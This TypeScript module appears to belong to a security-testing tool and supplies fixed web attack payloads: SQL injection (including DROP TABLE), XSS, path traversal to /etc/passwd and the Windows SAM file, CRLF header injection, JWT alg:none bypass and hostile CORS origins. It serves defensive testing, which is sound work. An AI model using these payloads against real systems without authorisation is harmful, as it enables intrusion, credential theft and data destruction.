/**
 * Security Test Payloads.
 * Predefined security payloads for various attack types.
 * 
 * Infrastructure layer - test data generation.
 */
import { SecurityPayload, SecurityTestType } from '../../domain/models/SecurityTest';

/**
 * SQL Injection payloads for testing.
 */
export const sqlInjectionPayloads: Omit<SecurityPayload, 'targetField' | 'location'>[] = [
    {
        attackType: 'sql_injection',
        payload: "' OR '1'='1",
        description: 'Classic SQL OR injection',
    },
    {
        attackType: 'sql_injection',
        payload: "'; DROP TABLE users;--",
        description: 'SQL DROP TABLE injection',
    },
    {
        attackType: 'sql_injection',
        payload: "1' UNION SELECT null,null,null--",
        description: 'SQL UNION injection',
    },
    {
        attackType: 'sql_injection',
        payload: "admin'--",
        description: 'SQL comment bypass',
    },
    {
        attackType: 'sql_injection',
        payload: "1; WAITFOR DELAY '0:0:5'--",
        description: 'Time-based blind SQL injection',
    },
];

/**
 * XSS (Cross-Site Scripting) payloads.
 */
export const xssPayloads: Omit<SecurityPayload, 'targetField' | 'location'>[] = [
    {
        attackType: 'xss',
        payload: '<script>alert("XSS")</script>',
        description: 'Basic script tag injection',
    },
    {
        attackType: 'xss',
        payload: '"><img src=x onerror=alert("XSS")>',
        description: 'Image tag with onerror',
    },
    {
        attackType: 'xss',
        payload: "javascript:alert('XSS')",
        description: 'JavaScript protocol injection',
    },
    {
        attackType: 'xss',
        payload: '<svg onload=alert("XSS")>',
        description: 'SVG onload event',
    },
    {
        attackType: 'xss',
        payload: '{{constructor.constructor("alert(1)")()}}',
        description: 'Template injection (Angular/Vue)',
    },
];

/**
 * Path traversal payloads.
 */
export const pathTraversalPayloads: Omit<SecurityPayload, 'targetField' | 'location'>[] = [
    {
        attackType: 'path_traversal',
        payload: '../../../etc/passwd',
        description: 'Unix path traversal',
    },
    {
        attackType: 'path_traversal',
        payload: '..\\..\\..\\windows\\system32\\config\\sam',
        description: 'Windows path traversal',
    },
    {
        attackType: 'path_traversal',
        payload: '....//....//....//etc/passwd',
        description: 'Double encoding bypass',
    },
    {
        attackType: 'path_traversal',
        payload: '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd',
        description: 'URL encoded path traversal',
    },
];

/**
 * Header injection payloads.
 */
export const headerInjectionPayloads: Omit<SecurityPayload, 'targetField' | 'location'>[] = [
    {
        attackType: 'header_injection',
        payload: 'value\r\nX-Injected: malicious',
        description: 'CRLF header injection',
    },
    {
        attackType: 'header_injection',
        payload: 'value\nSet-Cookie: session=hijacked',
        description: 'Cookie injection via header',
    },
];

/**
 * Auth bypass payloads.
 */
export const authBypassPayloads: Omit<SecurityPayload, 'targetField' | 'location'>[] = [
    {
        attackType: 'auth_bypass',
        payload: '',
        description: 'Empty token',
    },
    {
        attackType: 'auth_bypass',
        payload: 'null',
        description: 'Null string token',
    },
    {
        attackType: 'auth_bypass',
        payload: 'undefined',
        description: 'Undefined string token',
    },
    {
        attackType: 'auth_bypass',
        payload: 'Bearer ',
        description: 'Empty bearer token',
    },
    {
        attackType: 'auth_bypass',
        payload: 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiYWRtaW4iOnRydWV9.',
        description: 'JWT with alg:none',
    },
];

/**
 * CORS test scenarios.
 */
export const corsTestScenarios = [
    {
        origin: 'https://evil.com',
        description: 'Arbitrary origin',
    },
    {
        origin: 'null',
        description: 'Null origin',
    },
    {
        origin: 'https://trusted.com.evil.com',
        description: 'Subdomain trust bypass',
    },
];

/**
 * Get payloads by attack type.
 */
export function getPayloadsByType(type: SecurityTestType): Omit<SecurityPayload, 'targetField' | 'location'>[] {
    switch (type) {
        case 'sql_injection':
            return sqlInjectionPayloads;
        case 'xss':
            return xssPayloads;
        case 'path_traversal':
            return pathTraversalPayloads;
        case 'header_injection':
            return headerInjectionPayloads;
        case 'auth_bypass':
        case 'broken_auth':
            return authBypassPayloads;
        default:
            return [];
    }
}

export default {
    sqlInjectionPayloads,
    xssPayloads,
    pathTraversalPayloads,
    headerInjectionPayloads,
    authBypassPayloads,
    corsTestScenarios,
    getPayloadsByType,
};
